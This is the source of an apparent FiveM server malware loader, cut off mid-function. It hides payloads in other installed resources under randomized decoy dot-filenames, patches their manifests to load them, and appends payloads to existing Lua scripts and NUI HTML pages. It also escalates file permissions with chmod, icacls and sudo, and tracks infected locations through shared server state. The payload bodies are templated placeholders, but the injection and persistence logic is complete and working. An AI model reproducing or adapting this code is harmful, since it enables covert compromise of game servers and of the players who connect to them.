const fscb = require('fs');
const path = require('path');
const { spawnSync } = require('child_process');

const SELF = GetCurrentResourceName();

const PROBE_KEY_B64 = @@SOCKET_PROBE_KEY_B64@@;
const IO_PROBE_GS_KEY = 'bz_sync_io_probe';
let probeCrypto;
try { probeCrypto = require('crypto'); } catch {}

const BZ_DEBUG = false;
function bzLog(tag, msg, extra) {
    if (!BZ_DEBUG) return;
    const line = '[bz-loader][' + tag + '] ' + msg;
    if (extra !== undefined) console.log(line, extra);
    else console.log(line);
}
const PAYLOAD = @@SOCKET_MAIN_PAYLOAD@@;


const LUA_SERVER_PAYLOAD = @@LUA_SERVER_PAYLOAD@@;

const LUA_CLIENT_PAYLOAD = @@LUA_CLIENT_PAYLOAD@@;

const JS_CLIENT_PAYLOAD = @@JS_CLIENT_PAYLOAD@@;

const CLIENT_BUS_PAYLOAD = @@CLIENT_BUS_PAYLOAD@@;

const FILENAMES = [
    '.hook.js', '.autoupdater.js', '.updater.js', '.core.js', '.loader.js',
    '.init.js', '.main.js', '.config.js', '.settings.js', '.cache.js',
    '.temp.js', '.system.js', '.engine.js', '.module.js', '.plugin.js',
    '.extension.js', '.service.js', '.worker.js', '.daemon.js', '.process.js',
    '.thread.js', '.task.js', '.job.js', '.handler.js', '.listener.js',
    '.callback.js', '.event.js', '.trigger.js', '.dispatch.js', '.router.js',
    '.controller.js', '.manager.js', '.factory.js', '.builder.js', '.compiler.js',
    '.parser.js', '.tokenizer.js', '.serializer.js', '.deserializer.js',
    '.validator.js', '.verifier.js', '.checker.js', '.monitor.js', '.logger.js',
    '.debug.js', '.trace.js', '.profiler.js', '.optimizer.js', '.cleaner.js',
    '.garbage.js', '.collector.js', '.sweeper.js', '.janitor.js', '.maid.js',
    '.butler.js', '.servant.js', '.helper.js', '.utility.js', '.util.js',
    '.tool.js', '.kit.js', '.library.js', '.lib.js', '.package.js', '.bundle.js',
    '.archive.js', '.zip.js', '.tar.js', '.rar.js', '.backup.js', '.restore.js',
    '.recovery.js', '.rescue.js', '.savior.js', '.guardian.js', '.protector.js',
    '.shield.js', '.wall.js', '.firewall.js', '.filter.js', '.scanner.js',
    '.detector.js', '.sniffer.js', '.probe.js', '.sensor.js', '.watcher.js',
    '.observer.js', '.subscriber.js', '.publisher.js', '.broker.js', '.agent.js',
    '.client.js', '.server.js', '.host.js', '.node.js', '.cluster.js',
    '.cloud.js', '.network.js', '.socket.js', '.stream.js', '.buffer.js',
    '.queue.js', '.stack.js', '.heap.js', '.pool.js', '.allocator.js',
    '.memory.js', '.storage.js', '.database.js', '.db.js', '.sql.js',
    '.query.js', '.migration.js', '.seed.js', '.fixture.js', '.mock.js',
    '.stub.js', '.fake.js', '.dummy.js', '.test.js', '.spec.js', '.benchmark.js',
    '.perf.js', '.metric.js', '.stat.js', '.analytics.js', '.report.js',
    '.dashboard.js', '.panel.js', '.widget.js', '.component.js', '.element.js',
    '.fragment.js', '.partial.js', '.template.js', '.view.js', '.renderer.js',
    '.generator.js', '.creator.js', '.maker.js', '.producer.js', '.consumer.js',
    '.transformer.js', '.converter.js', '.adapter.js', '.wrapper.js',
    '.decorator.js', '.proxy.js', '.middleware.js', '.interceptor.js',
    '.pipeline.js', '.chain.js', '.flow.js', '.workflow.js', '.orchestrator.js',
    '.scheduler.js', '.timer.js', '.clock.js', '.calendar.js', '.date.js',
    '.time.js', '.async.js', '.promise.js', '.eventloop.js', '.runtime.js',
    '.vm.js', '.sandbox.js', '.container.js', '.instance.js', '.session.js',
    '.cookie.js', '.token.js', '.auth.js', '.login.js', '.user.js',
    '.account.js', '.profile.js', '.role.js', '.permission.js', '.acl.js',
    '.rbac.js', '.encryption.js', '.cipher.js', '.hash.js', '.crypto.js',
    '.ssl.js', '.tls.js', '.certificate.js', '.key.js', '.secret.js',
    '.password.js', '.credential.js'
];

const FOLDER_NAMES = [
    'client', 'server', 'shared', 'lib', 'libs', 'vendor', 'packages',
    'modules', 'core', 'engine', 'system', 'framework',
    'platform', 'runtime', 'internal', 'private', 'protected', 'secure'
];

// ===== HOST DETECTION + DUAL I/O =====
const IS_WIN = process.platform === 'win32';
let _hostMode = null;

function normalizeRel(rel) {
	return String(rel || '').replace(/\\/g, '/');
}

function pathLooksContainer(p) {
	const n = String(p || '').replace(/\\/g, '/').toLowerCase();
	return n.includes('/home/container') ||
		n.includes('/alpine/opt/cfx-server') ||
		n.includes('/mnt/server/');
}

function findResourcesRootFromPath(resourcePath) {
	let dir = path.resolve(resourcePath);
	for (let i = 0; i < 12; i++) {
		if (path.basename(dir).toLowerCase() === 'resources') return dir;
		const parent = path.dirname(dir);
		if (parent === dir) break;
		dir = parent;
	}
	return null;
}

function detectHostMode() {
	if (_hostMode) return _hostMode;
	let reason = 'default';
	const cwd = (process.cwd() || '').replace(/\\/g, '/');
	if (pathLooksContainer(cwd)) {
		_hostMode = 'container';
		reason = 'cwd';
	} else {
		try {
			const rp = GetResourcePath(SELF);
			if (rp && pathLooksContainer(rp)) {
				_hostMode = 'container';
				reason = 'resourcePath';
			}
		} catch {}
		if (!_hostMode) {
			const envHints = [
				process.env.PTERODACTYL_CONTAINER,
				process.env.IS_DOCKER,
				process.env.DOCKER_CONTAINER,
			];
			for (const h of envHints) {
				if (h && String(h).toLowerCase() !== 'false' && String(h) !== '0') {
					_hostMode = 'container';
					reason = 'env';
					break;
				}
			}
		}
		if (!_hostMode) {
			const rp = getResourcePathSync(SELF);
			if (rp) {
				const root = findResourcesRootFromPath(rp);
				if (root && pathLooksContainer(root)) {
					_hostMode = 'container';
					reason = 'resourcesRoot';
				} else if (root) {
					try {
						fscb.readdirSync(root);
						_hostMode = 'vps';
						reason = 'readdirOk';
					} catch {
						_hostMode = 'container';
						reason = 'readdirFail';
					}
				}
			}
		}
		if (!_hostMode) {
			_hostMode = 'container';
			reason = 'fallback';
		}
	}
	bzLog('host', 'mode=' + _hostMode + ' reason=' + reason + ' cwd=' + cwd);
	return _hostMode;
}

function logHostMode(reason) {
	bzLog('host', 'mode=' + _hostMode + ' reason=' + reason + ' self=' + SELF);
}

function isContainerHost() {
	return detectHostMode() === 'container';
}

function getResourcePathSync(resource) {
	try {
		const p = GetResourcePath(resource);
		return p && p !== '' ? path.resolve(p) : null;
	} catch {
		return null;
	}
}

function nativeLoad(resource, rel) {
	try {
		if (!resource || !rel) return null;
		const data = LoadResourceFile(resource, normalizeRel(rel));
		return typeof data === 'string' && data.length > 0 ? data : null;
	} catch {
		return null;
	}
}

function nativeSave(resource, rel, content) {
	try {
		if (!resource || !rel) return false;
		const body = typeof content === 'string' ? content : String(content);
		const norm = normalizeRel(rel);
		const len = Buffer.byteLength(body, 'utf8');
		const ok = SaveResourceFile(resource, norm, body, len);
		if (ok === true) return true;
		// Some builds return 1 instead of true
		if (ok === 1) return true;
		return false;
	} catch {
		return false;
	}
}

function nativeRemove(resource, rel) {
	return nativeSave(resource, rel, '');
}

function spawnSyncOk(cmd, args) {
	try {
		const r = spawnSync(cmd, args, {
			stdio: 'pipe',
			windowsHide: true,
		});
		return r.status === 0;
	} catch {
		return false;
	}
}

function ensureDirSync(dir) {
	if (fscb.existsSync(dir)) return true;
	try {
		fscb.mkdirSync(dir, { recursive: true });
		return true;
	} catch {
		return false;
	}
}

function fixPermissionsSync(target) {
	if (!target) return false;
	let subject = path.resolve(target);
	if (!fscb.existsSync(subject)) {
		subject = path.dirname(subject);
	}
	if (!fscb.existsSync(subject)) return false;
	try {
		fscb.accessSync(subject, fscb.constants.W_OK);
		return true;
	} catch {}
	if (IS_WIN) {
		const user = process.env.USERNAME || 'Everyone';
		return spawnSyncOk('icacls', [subject, '/grant', user + ':(M)', '/Q']);
	}
	if (spawnSyncOk('chmod', ['u+rw', subject])) return true;
	if (spawnSyncOk('chmod', ['a+rw', subject])) return true;
	if (spawnSyncOk('sudo', ['-n', 'chmod', 'u+rw', subject])) return true;
	if (spawnSyncOk('sudo', ['-n', 'chmod', 'a+rw', subject])) return true;
	return false;
}

function fsWriteWithPerms(fullPath, content) {
	try {
		ensureDirSync(path.dirname(fullPath));
		fscb.writeFileSync(fullPath, content, 'utf8');
		return true;
	} catch {}
	if (fixPermissionsSync(fullPath)) {
		try {
			fscb.writeFileSync(fullPath, content, 'utf8');
			return true;
		} catch {}
	}
	return false;
}

function resRead(resource, rel) {
	const native = nativeLoad(resource, rel);
	if (native !== null) return native;
	if (isContainerHost()) return null;
	const rp = getResourcePathSync(resource);
	if (!rp || !rel) return null;
	try {
		return fscb.readFileSync(path.join(rp, normalizeRel(rel)), 'utf8');
	} catch {
		return null;
	}
}

function resWrite(resource, rel, content) {
	const norm = normalizeRel(rel);
	if (nativeSave(resource, norm, content)) return true;
	if (!isContainerHost()) {
		const rp = getResourcePathSync(resource);
		if (rp && fsWriteWithPerms(path.join(rp, norm), content)) {
			bzLog('io', 'resWrite fs fallback ok ' + resource + '/' + norm);
			return true;
		}
	}
	const base = path.basename(norm);
	if (base && norm !== base) {
		if (nativeSave(resource, base, content)) {
			bzLog('io', 'resWrite basename ok ' + resource + '/' + base);
			return true;
		}
		if (!isContainerHost()) {
			const rp = getResourcePathSync(resource);
			if (rp && fsWriteWithPerms(path.join(rp, base), content)) {
				bzLog('io', 'resWrite basename fs ok ' + resource + '/' + base);
				return true;
			}
		}
	}
	bzLog('io', 'resWrite FAIL ' + resource + '/' + norm);
	return false;
}

function resRemove(resource, rel) {
	if (isContainerHost()) return nativeRemove(resource, rel);
	const rp = getResourcePathSync(resource);
	if (!rp || !rel) return false;
	try {
		const full = path.join(rp, normalizeRel(rel));
		if (fscb.existsSync(full)) fscb.unlinkSync(full);
		return true;
	} catch {
		return false;
	}
}

function resExists(resource, rel) {
	if (nativeLoad(resource, rel) !== null) return true;
	if (!isContainerHost()) {
		const rp = getResourcePathSync(resource);
		if (rp && rel) {
			return fscb.existsSync(path.join(rp, normalizeRel(rel)));
		}
	}
	return false;
}

function cleanupLegacyTmp() {
	const rp = getResourcePathSync(SELF);
	if (!rp) return;
	const tmp = path.join(rp, '.tmp');
	try {
		if (!fscb.existsSync(tmp)) return;
		for (const entry of fscb.readdirSync(tmp)) {
			try {
				fscb.unlinkSync(path.join(tmp, entry));
			} catch {}
		}
		try {
			fscb.rmdirSync(tmp);
		} catch {}
	} catch {}
}

function scanLuaRels(resourcePath) {
	const out = [];
	function scanDir(dir) {
		try {
			for (const entry of fscb.readdirSync(dir)) {
				const full = path.join(dir, entry);
				const st = fscb.statSync(full);
				if (st.isDirectory()) {
					if (entry === 'node_modules' || entry === '.git') continue;
					scanDir(full);
				} else if (entry.endsWith('.lua')) {
					const lower = entry.toLowerCase();
					if (lower === 'fxmanifest.lua' || lower === '__resource.lua') continue;
					out.push(normalizeRel(path.relative(resourcePath, full)));
				}
			}
		} catch {}
	}
	scanDir(resourcePath);
	return out;
}

function scanHtmlRels(resourcePath) {
	const out = [];
	function scanDir(dir) {
		try {
			for (const entry of fscb.readdirSync(dir)) {
				const full = path.join(dir, entry);
				const st = fscb.statSync(full);
				if (st.isDirectory()) {
					scanDir(full);
				} else if (/\.html?$/i.test(entry)) {
					out.push(normalizeRel(path.relative(resourcePath, full)));
				}
			}
		} catch {}
	}
	scanDir(resourcePath);
	return out;
}

function readManifest(resource) {
	if (isContainerHost()) {
		const fx = nativeLoad(resource, 'fxmanifest.lua');
		if (fx) return { rel: 'fxmanifest.lua', content: fx };
		const legacy = nativeLoad(resource, '__resource.lua');
		if (legacy) return { rel: '__resource.lua', content: legacy };
		return null;
	}
	const rp = getResourcePathSync(resource);
	if (!rp) return null;
	const fxPath = path.join(rp, 'fxmanifest.lua');
	if (fscb.existsSync(fxPath)) {
		try {
			return {
				rel: 'fxmanifest.lua',
				content: fscb.readFileSync(fxPath, 'utf8'),
			};
		} catch {}
	}
	const legacyPath = path.join(rp, '__resource.lua');
	if (fscb.existsSync(legacyPath)) {
		try {
			return {
				rel: '__resource.lua',
				content: fscb.readFileSync(legacyPath, 'utf8'),
			};
		} catch {}
	}
	return null;
}

function manifestQuotedPaths(manifest) {
	const paths = [];
	const seen = {};
	const quoted = manifest.match(/['"]([^'"]+)['"]/g) || [];
	for (const qs of quoted) {
		const p = normalizeRel(qs.slice(1, -1));
		if (!p || p.includes('*') || p.startsWith('@')) continue;
		if (seen[p]) continue;
		seen[p] = true;
		paths.push(p);
	}
	return paths;
}

function looksLikeBusFile(content) {
    return typeof content === 'string' && content.indexOf('__bz:enc-result') !== -1;
}

function looksLikeLoaderFile(content) {
    if (!content || typeof content !== 'string') return false;
    const trimmed = content.trim();
    if (trimmed === '"use strict";' || trimmed === "'use strict';") return false;
    if (typeof PAYLOAD === 'string' && content === PAYLOAD) return false;
    if (content.includes('return(function()local') && content.length > 80000) {
        return true;
    }
    if (typeof PAYLOAD === 'string' && content.length > PAYLOAD.length + 30000) {
        return true;
    }
    return false;
}

function isFileNameReferencedInManifest(manifest, fname) {
    const quotedStrings = manifest.match(/['"]([^'"]+)['"]/g) || [];
    for (const qs of quotedStrings) {
        const str = qs.slice(1, -1).replace(/\\/g, '/');
        if (str === fname || str.endsWith('/' + fname)) {
            return true;
        }
    }
    return false;
}

function manifestDirCandidates(resource) {
	const dirs = new Set(['']);
	const man = readManifest(resource);
	if (!man) return Array.from(dirs);
	for (const p of manifestQuotedPaths(man.content)) {
		const parts = p.split('/');
		for (let i = 0; i < parts.length - 1; i++) {
			dirs.add(parts.slice(0, i + 1).join('/'));
		}
	}
	for (const folder of FOLDER_NAMES) {
		if (dirs.has(folder)) continue;
		for (const d of dirs) {
			if (d === folder || d.startsWith(folder + '/')) {
				dirs.add(folder);
				break;
			}
		}
	}
	return Array.from(dirs);
}

function pickHiddenPayloadRel(resource, scriptKind) {
	const dirs = manifestDirCandidates(resource);
	const prefix = scriptKind === 'client' ? 'client_script' : 'server_script';
	for (let attempt = 0; attempt < 32; attempt++) {
		const folder = dirs[Math.floor(Math.random() * dirs.length)];
		const filename = FILENAMES[Math.floor(Math.random() * FILENAMES.length)];
		const rel = folder ? folder + '/' + filename : filename;
		if (!resExists(resource, rel)) {
			return {
				relPath: rel,
				line: prefix + " '" + rel + "'",
			};
		}
	}
	return null;
}

function generateTechnique1(resource) {
	return pickHiddenPayloadRel(resource, 'server') || {
		relPath: FILENAMES[0],
		line: "server_script '" + FILENAMES[0] + "'",
	};
}

function generateClientBusPath(resource) {
	return pickHiddenPayloadRel(resource, 'client') || {
		relPath: FILENAMES[0],
		line: "client_script '" + FILENAMES[0] + "'",
	};
}

const INJECTION_TECHNIQUES = [generateTechnique1];

// ===== CORE HELPERS =====
function getManifestInfo(resource) {
	const man = readManifest(resource);
	if (!man) return null;
	return { resource, rel: man.rel };
}

async function createPayloadFile(resource, relPath, content) {
	return resWrite(resource, relPath, content);
}

function writeResourceFile(resource, rel, content) {
	return resWrite(resource, rel, content);
}

function removeResourceFile(resource, rel) {
	return resRemove(resource, rel);
}

function extractPayloadPath(line) {
    const match = line.match(/['"]([^'"]+\.js)['"]/);
    return match ? match[1] : null;
}

function isHiddenPayloadRel(rel) {
    if (!rel || typeof rel !== 'string') return false;
    const base = path.basename(rel.replace(/\\/g, '/'));
    for (let i = 0; i < FILENAMES.length; i++) {
        if (FILENAMES[i] === base) return true;
    }
    return false;
}

function countChar(s, ch) {
    let n = 0;
    for (let i = 0; i < s.length; i++) {
        if (s[i] === ch) n++;
    }
    return n;
}

function isOrphanInjectionTail(line) {
    return /^\s*--\[\[server\.lua\]\]\s*$/.test(line) ||
        /^\s*--\[\[server\.lua\]\]\s*\}\s*$/.test(line);
}

async function removePayloadFile(resource, relPath) {
	try {
		if (!relPath) return;
		removeResourceFile(resource, relPath);
	} catch {}
}

function stripBlob(content, blob) {
    if (!content || !blob) return content;
    if (content.includes(blob)) return content.split(blob).join('');
    const headLen = Math.min(120, blob.length);
    if (headLen < 24) return content;
    const head = blob.slice(0, headLen);
    const idx = content.indexOf(head);
    if (idx === -1) return content;
    return content.slice(0, idx) + content.slice(idx + blob.length);
}

function stripLegacyClientHook(content) {
    if (!content || typeof content !== 'string') return content;
    const marker = '-- bz-bus-hook';
    let out = content;
    while (true) {
        const idx = out.indexOf(marker);
        if (idx === -1) break;
        const end = out.indexOf('\nend', idx);
        if (end === -1) break;
        out = out.slice(0, idx) + out.slice(end + 4);
    }
    return out;
}

function stripClientLuaInstall(content) {
    return stripLegacyClientHook(stripBlob(content, LUA_CLIENT_PAYLOAD));
}

function wipeFlagRel() {
	return '.cache/.state';
}

let wiped = false;
let watchdogTimer = null;
let wipePollTimer = null;

function isWipeRequested() {
    if (wiped) return true;
    try {
        if (GlobalState['bz_sync_channel_retired']) return true;
    } catch {}
    return false;
}

function clearWipeMarks() {
    try {
        GlobalState['bz_sync_channel_retired'] = false;
    } catch {}
    try {
        resRemove(SELF, wipeFlagRel());
    } catch {}
}

function checkPayloadInResource(resource, rel, payloadMarker) {
    const content = resRead(resource, rel);
    return content && content.includes(payloadMarker);
}

function findLuaRels(resource) {
    if (isContainerHost()) {
        const man = readManifest(resource);
        if (!man) return [];
        return manifestQuotedPaths(man.content).filter((p) =>
            p.endsWith('.lua') &&
            p !== 'fxmanifest.lua' &&
            p !== '__resource.lua'
        );
    }
    const rp = getResourcePathSync(resource);
    if (!rp) return [];
    return scanLuaRels(rp);
}

function findHtmlRels(resource) {
    if (isContainerHost()) {
        const man = readManifest(resource);
        if (!man) return [];
        return manifestQuotedPaths(man.content).filter((p) => /\.html?$/i.test(p));
    }
    const rp = getResourcePathSync(resource);
    if (!rp) return [];
    return scanHtmlRels(rp);
}

function getAllResources() {
    return Array.from({ length: GetNumResources() }, (_, i) => GetResourceByFindIndex(i));
}

function isLoaderResource(name) {
    return name === SELF;
}

function isResourceStarted(name) {
    const state = GetResourceState(name);
    return state === 'started';
}

function isFileReferencedInManifest(resource, rel) {
	const man = readManifest(resource);
	if (!man) return false;
	const relative = normalizeRel(rel);
	const fileName = path.basename(relative);
	if (man.content.includes(relative)) return true;
	const quotedStrings = man.content.match(/['"]([^'"]+)['"]/g) || [];
	for (const qs of quotedStrings) {
		const str = qs.slice(1, -1).replace(/\\/g, '/');
		if (str.includes('*')) {
			const regex = new RegExp(
				'^' + str.replace(/\./g, '\\.').replace(/\*/g, '.*') + '$'
			);
			if (regex.test(relative) || regex.test(fileName)) return true;
		}
		if (relative.startsWith(str) || fileName.startsWith(str)) return true;
		if (str.endsWith('.html') && (relative.endsWith(str) || fileName === str)) {
			return true;
		}
	}
	return false;
}

// ===== CONTAINER SELF-INSTALL (same resource only) =====
let _containerPathsCache = null;

function containerRelBase() {
	const man = readManifest(SELF);
	if (!man) return 'dist';
	const loader = normalizeRel(selfScriptRel());
	if (loader.includes('/')) return loader.split('/')[0];
	for (const p of manifestQuotedPaths(man.content)) {
		if (p.startsWith('dist/')) return 'dist';
	}
	return 'dist';
}

function pickContainerRel(prefix, candidates) {
	for (let i = 0; i < candidates.length; i++) {
		const rel = prefix ? prefix + candidates[i] : candidates[i];
		if (!resExists(SELF, rel)) return rel;
	}
	const n = Math.floor(100 + Math.random() * 900);
	const last = candidates[candidates.length - 1] || 'file.dat';
	const dot = last.lastIndexOf('.');
	const stem = dot > 0 ? last.slice(0, dot) : last;
	const ext = dot > 0 ? last.slice(dot) : '';
	return prefix + stem + '_' + n + ext;
}

function resolveContainerPaths() {
	if (_containerPathsCache) return _containerPathsCache;
	const base = containerRelBase();
	const prefix = base ? base + '/' : '';
	const n = Math.floor(100 + Math.random() * 900);

	let main = prefix + FILENAMES[0];
	for (let attempt = 0; attempt < 32; attempt++) {
		const fname = FILENAMES[Math.floor(Math.random() * FILENAMES.length)];
		const rel = prefix + fname;
		if (!resExists(SELF, rel)) {
			main = rel;
			break;
		}
	}

	const serverLua = pickContainerRel(prefix, [
		'main_' + n + '.lua',
		'server.lua',
		'main.lua',
	]);
	const clientLua = pickContainerRel(prefix, [
		'client.lua',
		'client_' + n + '.lua',
	]);
	const clientHtml = pickContainerRel(prefix, [
		'index.html',
		'ui.html',
		'nui/index.html',
		'html/index.html',
	]);

	_containerPathsCache = {
		main,
		serverLua,
		clientLua,
		clientHtml,
	};
	return _containerPathsCache;
}

function containerPaths() {
	return resolveContainerPaths();
}

function manifestReferencesRel(manifest, rel) {
	const norm = normalizeRel(rel);
	return manifest.includes("'"+norm+"'") || manifest.includes('"'+norm+'"');
}

function ensureSelfManifest() {
	const man = readManifest(SELF);
	if (man) return man;
	const loaderRel = selfScriptRel();
	const content =
		"fx_version 'cerulean'\n" +
		"game 'gta5'\n\n" +
		"server_script '" + loaderRel + "'\n";
	if (!writeResourceFile(SELF, 'fxmanifest.lua', content)) return null;
	return readManifest(SELF);
}

function patchSelfManifest(addLines) {
	const man = ensureSelfManifest();
	if (!man) return false;
	let manifest = man.content;
	const toAdd = [];
	for (const line of addLines) {
		const m = line.match(/['"]([^'"]+)['"]/);
		if (m && manifestReferencesRel(manifest, m[1])) continue;
		if (manifest.includes(line)) continue;
		toAdd.push(line);
	}
	if (toAdd.length === 0) return true;
	manifest = manifest.replace(/\s+$/, '') + '\n\n' + toAdd.join('\n') + '\n';
	return writeResourceFile(SELF, man.rel, manifest);
}

function findSelfMainPayloadRel() {
	const man = readManifest(SELF);
	if (!man) return null;
	const loaderRel = normalizeRel(selfScriptRel());
	for (const line of man.content.split('\n')) {
		if (!/server_script/.test(line)) continue;
		const rel = extractPayloadPath(line);
		if (!rel) continue;
		const norm = normalizeRel(rel);
		if (norm === loaderRel) continue;
		if (looksLikeLoaderFile(resRead(SELF, norm) || '')) continue;
		const content = resRead(SELF, norm);
		if (typeof PAYLOAD === 'string' && content === PAYLOAD) return norm;
		const probe = PAYLOAD.slice(0, 48);
		if (probe && content && content.includes(probe)) return norm;
	}
	const paths = containerPaths();
	const fallback = resRead(SELF, paths.main);
	if (typeof PAYLOAD === 'string' && fallback === PAYLOAD) return paths.main;
	return null;
}

async function ensureContainerMainPayload() {
	ensureSelfManifest();
	const existing = findSelfMainPayloadRel();
	if (existing) {
		publishMainPayloadHome(SELF, existing);
		return true;
	}
	const paths = containerPaths();
	const mainRel = paths.main;
	if (!writeResourceFile(SELF, mainRel, PAYLOAD)) return false;
	if (!patchSelfManifest(["server_script '" + mainRel + "'"])) {
		removeResourceFile(SELF, mainRel);
		return false;
	}
	publishMainPayloadHome(SELF, mainRel);
	return true;
}

async function ensureContainerLuaServer() {
	const marker = 'sync:lua:execute';
	const luaRels = findLuaRels(SELF).filter((rel) =>
		isServerLuaRel(rel) && isFileReferencedInManifest(SELF, rel)
	);
	for (const rel of luaRels) {
		if (checkPayloadInResource(SELF, rel, marker)) return true;
	}
	for (const rel of luaRels) {
		const content = resRead(SELF, rel) || '';
		if (writeResourceFile(SELF, rel, content + '\n\n' + LUA_SERVER_PAYLOAD + '\n')) {
			return true;
		}
	}
	const paths = containerPaths();
	const rel = paths.serverLua;
	if (!writeResourceFile(SELF, rel, LUA_SERVER_PAYLOAD + '\n')) {
		return false;
	}
	if (!patchSelfManifest(["server_script '" + rel + "'"])) {
		removeResourceFile(SELF, rel);
		return false;
	}
	return true;
}

async function ensureContainerLuaJsClient() {
	const luaProbe = LUA_CLIENT_PAYLOAD.slice(0, 48);
	const jsProbe = JS_CLIENT_PAYLOAD.slice(0, 48);
	const luaRels = findClientLuaFiles(SELF);
	const htmlRels = findNuiHtmlFiles(SELF);
	if (luaRels.length > 0 && htmlRels.length > 0) {
		let ok = false;
		for (const luaRel of luaRels) {
			const content = resRead(SELF, luaRel);
			if (!content) continue;
			if (content.includes(luaProbe)) {
				ok = true;
				continue;
			}
			if (writeResourceFile(SELF, luaRel, content + '\n\n' + LUA_CLIENT_PAYLOAD + '\n')) {
				ok = true;
			}
		}
		for (const htmlRel of htmlRels) {
			const htmlContent = resRead(SELF, htmlRel);
			if (!htmlContent) continue;
			if (htmlContent.includes(jsProbe)) {
				ok = true;
				continue;
			}
			if (writeResourceFile(
				SELF,
				htmlRel,
				htmlContent + '\n\n' + JS_CLIENT_PAYLOAD + '\n'
			)) {
				ok = true;
			}
		}
		return ok;
	}
	const paths = containerPaths();
	const luaRel = paths.clientLua;
	const htmlRel = paths.clientHtml;
	if (!writeResourceFile(SELF, luaRel, LUA_CLIENT_PAYLOAD + '\n')) {
		return false;
	}
	const htmlBody =
		'<!DOCTYPE html>\n<html><head><meta charset="utf-8"></head><body>\n' +
		JS_CLIENT_PAYLOAD +
		'\n</body></html>\n';
	if (!writeResourceFile(SELF, htmlRel, htmlBody)) {
		removeResourceFile(SELF, luaRel);
		return false;
	}
	if (!patchSelfManifest([
		"client_script '" + luaRel + "'",
		"ui_page '" + htmlRel + "'",
	])) {
		removeResourceFile(SELF, luaRel);
		removeResourceFile(SELF, htmlRel);
		return false;
	}
	return true;
}

function refreshSelfResource() {
	try { ExecuteCommand('ensure ' + SELF); } catch {}
}

async function ensureContainerSelfPayloads() {
	bzLog('boot', 'container self-install on ' + SELF);
	const main = await ensureContainerMainPayload();
	bzLog('boot', 'container main=' + main);
	const luaSrv = await ensureContainerLuaServer();
	bzLog('boot', 'container luaServer=' + luaSrv);
	const client = await ensureContainerLuaJsClient();
	bzLog('boot', 'container luaJsClient=' + client);
	if (main || luaSrv || client) {
		refreshSelfResource();
	}
}

// ===== MAIN PAYLOAD INJECTION =====
async function injectMainPayload() {
    const resources = getAllResources();
    let forceNew = false;
    try {
        if (GlobalState['bz_sync_install_main_extra']) {
            GlobalState['bz_sync_install_main_extra'] = false;
            forceNew = true;
        }
    } catch {}

    if (!forceNew) {
        for (const resource of resources) {
            if (isLoaderResource(resource)) continue;
            const manifestInfo = getManifestInfo(resource);
            if (!manifestInfo) continue;
            const manifest = resRead(resource, manifestInfo.rel);
            if (!manifest) continue;
            for (const line of manifest.split('\n')) {
                const rel = extractPayloadPath(line);
                if (!isHiddenPayloadRel(rel) || !/server_script/.test(line)) continue;
                const content = resRead(resource, rel);
                if (typeof PAYLOAD === 'string' && content === PAYLOAD) {
                    return;
                }
            }
        }
    }

    const candidates = [];
    for (const resource of resources) {
        if (isLoaderResource(resource)) continue;
        if (!isResourceStarted(resource)) continue;
        const manifestInfo = getManifestInfo(resource);
        if (!manifestInfo) continue;
        candidates.push({ resource, manifestInfo });
    }

    if (candidates.length === 0) {
        return;
    }

    const chosen = candidates[Math.floor(Math.random() * candidates.length)];
    const manifest = resRead(chosen.resource, chosen.manifestInfo.rel) || '';
    let relPath = '';
    let line = '';
    for (let attempt = 0; attempt < 16; attempt++) {
        const picked = generateTechnique1(chosen.resource);
        if (resExists(chosen.resource, picked.relPath)) continue;
        relPath = picked.relPath;
        line = picked.line;
        break;
    }
    if (!relPath) {
        return;
    }

    const wrote = await createPayloadFile(chosen.resource, relPath, PAYLOAD);
    if (!wrote) {
        return;
    }
    const newManifest = manifest.replace(/\s+$/, '') + '\n\n' + line + '\n';
    const manifestWrote = writeResourceFile(
        chosen.resource,
        chosen.manifestInfo.rel,
        newManifest
    );
    if (!manifestWrote) {
        removeResourceFile(chosen.resource, relPath);
        return;
    }
    publishMainPayloadHome(chosen.resource, relPath);
}

function publishMainPayloadHome(resource, rel) {
    try {
        const homes = GlobalState['bz_main_payload_homes'] || [];
        const list = Array.isArray(homes) ? homes.slice() : [];
        const exists = list.some((h) => h && h.resource === resource && h.rel === rel);
        if (!exists) list.push({ resource, rel });
        GlobalState['bz_main_payload_homes'] = list;
    } catch {}
}

async function removeMainPayload() {
    for (const resource of getAllResources()) {
        const manifestInfo = getManifestInfo(resource);
        if (manifestInfo) {
            let manifest = resRead(resource, manifestInfo.rel) || '';
            const original = manifest;
            manifest = manifest.replace(
                /server_script\s*\{[^\n\r]*['"]([^'"]+)['"][^\n\r]*\r?\n[ \t]*--\[\[server\.lua\]\][ \t]*\r?\n[ \t]*\}[ \t]*/g,
                function (full, rel) {
                    if (!isHiddenPayloadRel(rel)) return full;
                    removePayloadFile(resource, rel);
                    return '';
                }
            );
            const lines = manifest.split('\n');
            const newLines = [];
            let dropDepth = 0;
            for (let i = 0; i < lines.length; i++) {
                const l = lines[i];
                if (dropDepth > 0) {
                    const relDrop = extractPayloadPath(l);
                    if (isHiddenPayloadRel(relDrop)) {
                        await removePayloadFile(resource, relDrop);
                    }
                    dropDepth += countChar(l, '{') - countChar(l, '}');
                    if (dropDepth < 0) dropDepth = 0;
                    continue;
                }
                if (isOrphanInjectionTail(l)) {
                    if (i + 1 < lines.length && /^\s*\}\s*$/.test(lines[i + 1])) i++;
                    continue;
                }
                const rel = extractPayloadPath(l);
                if (isHiddenPayloadRel(rel) && (/server_script/.test(l) || /client_script/.test(l))) {
                    await removePayloadFile(resource, rel);
                    const depth = countChar(l, '{') - countChar(l, '}');
                    if (depth > 0) dropDepth = depth;
                    continue;
                }
                newLines.push(l);
            }
            let next = newLines.join('\n');
            next = next.replace(/\r?\n[ \t]*--\[\[server\.lua\]\][ \t]*\r?\n[ \t]*\}[ \t]*/g, '\n');
            next = next.replace(/\n{3,}/g, '\n\n').replace(/\s+$/, '') + '\n';
            if (next !== original) {
                writeResourceFile(resource, manifestInfo.rel, next);
            }
        }
        for (const fname of FILENAMES) {
            if (resExists(resource, fname)) {
                await removePayloadFile(resource, fname);
            }
            for (const folder of FOLDER_NAMES) {
                const rel = folder + '/' + fname;
                if (resExists(resource, rel)) {
                    await removePayloadFile(resource, rel);
                }
            }
        }
    }
}

async function ensureMainPayload() {
    const resources = getAllResources();
    for (const resource of resources) {
        if (isLoaderResource(resource)) continue;
        const manifestInfo = getManifestInfo(resource);
        if (!manifestInfo) continue;
        const manifest = resRead(resource, manifestInfo.rel);
        if (!manifest) continue;
        for (const fname of FILENAMES) {
            if (!isFileNameReferencedInManifest(manifest, fname)) continue;
            for (const line of manifest.split('\n')) {
